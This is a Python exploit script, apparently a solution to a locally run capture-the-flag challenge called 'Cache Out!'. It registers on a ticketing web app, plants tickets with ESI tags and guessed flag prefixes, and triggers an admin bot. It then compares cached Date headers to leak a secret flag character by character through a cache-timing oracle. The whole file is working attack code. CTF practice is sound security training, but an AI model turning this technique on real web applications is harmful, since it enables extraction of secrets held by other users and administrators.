#!/usr/bin/env python3
"""Cache-oracle prefix extractor for the local Cache Out! recreation.

Based on miauzxw's writeup. Probe one prefix: create a ticket with that prefix
as subject and an ESI tag in the body, escalate, then GET the review twice and
compare the frozen backend Date. Equal Date + older than first GET = the bot's
copy was cached = the prefix matched a verified ticket (the flag).

Usage:
  python probe.py http://127.0.0.1:6014 "flag{h"     # probe a prefix
  python probe.py http://127.0.0.1:6014 --extract    # full prefix walk
"""
import sys, time, re, urllib.parse, urllib.request, http.cookiejar

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:6014"
CJ = http.cookiejar.CookieJar()
OP = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CJ))
CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789}_ABCDEFGHIJKLMNOPQRSTUVWXYZ{!-."


def post(path, data):
    body = urllib.parse.urlencode(data).encode()
    return OP.open(urllib.request.Request(BASE + path, data=body), timeout=8).read()


def get_headers(url):
    r = OP.open(urllib.request.Request(url), timeout=8)
    return dict(r.headers)


def probe(prefix):
    # register once per process
    if not list(CJ):
        post("/register", {"name": "probe"})
    post("/tickets/new", {"subject": prefix,
                          "body": '<p>Search panel check.</p><esi:comment text="n"/>'})
    # find the newest ticket id from dashboard
    dash = OP.open(BASE + "/dashboard", timeout=8).read().decode()
    ids = re.findall(r"/tickets/([0-9a-f]{32})", dash)
    if not ids:
        return False
    tid = ids[-1]   # newest ticket (dashboard lists oldest first)
    post(f"/tickets/{tid}/report", {})
    time.sleep(4)  # bot latency + edge
    url = f"{BASE}/admin/review/{'?id='+tid}"  # review found via ticket map by id
    # the app keys review by a random review id; discover it from the ticket page
    page = OP.open(BASE + f"/tickets/{tid}", timeout=8).read().decode()
    m = re.search(r"/admin/review/([0-9a-f]{32})", page)
    if not m:
        return False
    url = f"{BASE}/admin/review/{m.group(1)}"
    h1 = get_headers(url)
    d1 = h1.get("X-Origin-Date") or h1.get("Date", "")
    time.sleep(5)
    h2 = get_headers(url)
    d2 = h2.get("X-Origin-Date") or h2.get("Date", "")
    return d1 == d2


def extract():
    known = "flag{"
    while True:
        hit = None
        for c in CHARSET:
            if probe(known + c):
                hit = c
                break
        if not hit:
            print("no further char; final:", known)
            break
        known += hit
        print("current:", known, flush=True)
        if hit == "}":
            break
    return known


if __name__ == "__main__":
    if len(sys.argv) > 2 and sys.argv[2] == "--extract":
        extract()
    else:
        p = sys.argv[2] if len(sys.argv) > 2 else "flag{"
        print("HIT" if probe(p) else "MISS", "prefix:", p)
